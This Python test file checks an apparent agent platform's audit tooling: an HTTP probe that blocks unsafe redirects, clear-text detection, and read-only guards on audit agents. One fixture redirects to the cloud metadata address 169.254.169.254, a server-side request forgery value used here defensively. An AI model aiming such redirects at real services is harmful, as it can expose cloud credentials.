        with http_server(lambda path: (302, [("Location", "http://169.254.169.254/")])) as url:
            self.assertIn("not the address confirmed", live_mod.probe(url, url, allow_private=True)["result"]["error"])
        with http_server(lambda path: (302, [("Location", path + "x")])) as url:
            self.assertIn("redirects", live_mod.probe(url, url, allow_private=True)["result"]["error"])

    def test_probe_command_needs_a_confirmed_target(self):
        cmd = ["python3", str(SCRIPTS / "live-evidence.py"), "--probe", "https://app.example.com", "--dir", str(self.dir)]
        self.target("supabase", targets={"http": "https://app.example.com"})
        self.assertEqual(run(cmd).returncode, 3)
        self.target("http", targets={"http": "https://else.example.com"})
        self.assertEqual(run(cmd).returncode, 3)
        self.assertFalse((self.dir / "live/http-probe.json").exists())

    def served(self, answers):
        """served_over_http when `answers` maps an address to (status, location)."""
        def get(url, timeout):
            status, location = answers[url]
            msg = email.message.Message()
            if location:
                msg["Location"] = location
            return status, msg
        with unittest.mock.patch.object(live_mod, "_get", get), unittest.mock.patch.object(live_mod, "check_address"):
            return live_mod.probe("https://app.example/", "app.example")["result"]["served_over_http"]

    def test_clear_text_is_reported_only_when_a_page_is_served(self):
        home = {"https://app.example/": (200, None), "https://www.app.example/": (200, None)}
        self.assertFalse(self.served({**home, "http://app.example/": (301, "http://www.app.example/"),
                                      "http://www.app.example/": (301, "https://www.app.example/")}))
        self.assertFalse(self.served({**home, "http://app.example/": (403, None)}))
        self.assertTrue(self.served({**home, "http://app.example/": (200, None)}))


class AuditIsSeparateFromReviews(unittest.TestCase):
    def setUp(self):
        self.reg = aplib.load_yaml(SRC / "agent-platform/registry/agents.yaml")
        self.audit_only = {a["id"] for a in self.reg["agents"]} - {a["id"] for a in aplib.agents_for(self.reg, "review")}

    def test_audit_only_agents_are_not_in_review_workflows(self):
        self.assertEqual(len(self.audit_only), 6)
        for cmd in ("review", "review-full"):
            text = (SRC / f".agents/skills/{cmd}/SKILL.md").read_text()
            for a in self.audit_only:
                self.assertNotIn(a, text)

    def test_audit_only_agents_are_guarded_like_the_others(self):
        guard = aplib.load_script("guard-readonly")
        self.assertLessEqual(self.audit_only, guard.review_agent_ids())
        for cmd in ("python3 agent-platform/scripts/live-evidence.py --probe https://example.com",
                    "python3 agent-platform/scripts/run-deps-audit.py",
                    "python3 agent-platform/scripts/run-project-checks.py"):
            p = run(["python3", str(SCRIPTS / "guard-readonly.py"), "--check", cmd])
            self.assertNotEqual(p.returncode, 0, cmd)
        # the script reviewers may run has no option that reaches the network of the audited project
        self.assertNotIn("npm", (SCRIPTS / "run-static-analysis.py").read_text())

    def test_repository_cannot_replace_the_audit_policy(self):
        repo = TempRepo(with_platform=False)
        try:
            repo.write("agent-platform/policies/audit-policy.yaml", "version: 99\n")
            self.assertEqual(aplib.platform_paths(repo.path)["audit_policy"],
                             SRC / "agent-platform/policies/audit-policy.yaml")
        finally:
            repo.close()


if __name__ == "__main__":
    unittest.main()
